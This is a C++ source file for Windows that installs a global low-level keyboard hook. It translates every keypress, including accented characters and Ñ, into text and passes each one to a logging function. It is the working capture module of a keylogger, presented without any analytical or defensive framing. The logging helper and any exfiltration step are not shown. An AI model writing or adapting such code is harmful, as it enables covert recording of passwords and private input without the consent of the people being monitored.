#include "KeyHook.h"
#include "Utils.h"
#include <windows.h>

HHOOK hKeyHook = NULL;

namespace KeyHook {

    bool InstallHook() {
        hKeyHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, GetModuleHandle(NULL), 0);
        return hKeyHook != NULL;
    }

    void UninstallHook() {
        if (hKeyHook) {
            UnhookWindowsHookEx(hKeyHook);
            hKeyHook = NULL;
        }
    }

    std::string TranslateKey(DWORD vkCode, bool caps, bool shift) {
        if (vkCode == VK_BACK) return "[BACKSPACE]";
        if (vkCode == VK_RETURN) return "\n";
        if (vkCode == VK_SPACE) return " ";
        if (vkCode == VK_TAB) return "[TAB]";
        if (vkCode == VK_SHIFT || vkCode == VK_LSHIFT || vkCode == VK_RSHIFT) return "";

        // Lógica Unicode para Ñ y tildes
        BYTE keyboardState[256];
        GetKeyboardState(keyboardState);
        keyboardState[VK_SHIFT] = shift ? 0x80 : 0;
        keyboardState[VK_CAPITAL] = caps ? 1 : 0;

        WCHAR unicodeChar[5];
        int result = ToUnicode(vkCode, MapVirtualKey(vkCode, MAPVK_VK_TO_VSC), keyboardState, unicodeChar, 4, 0);

        if (result > 0) {
            std::wstring ws(unicodeChar);
            return std::string(ws.begin(), ws.end());
        }
        return "";
    }

    LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
        if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
            KBDLLHOOKSTRUCT *pKeyBoard = (KBDLLHOOKSTRUCT *)lParam;
            
            bool shift = (GetKeyState(VK_SHIFT) & 0x8000) != 0;
            bool caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;

            std::string key = TranslateKey(pKeyBoard->vkCode, caps, shift);
            if (!key.empty()) {
                Utils::WriteLog(key);
            }
        }
        return CallNextHookEx(hKeyHook, nCode, wParam, lParam);
    }
}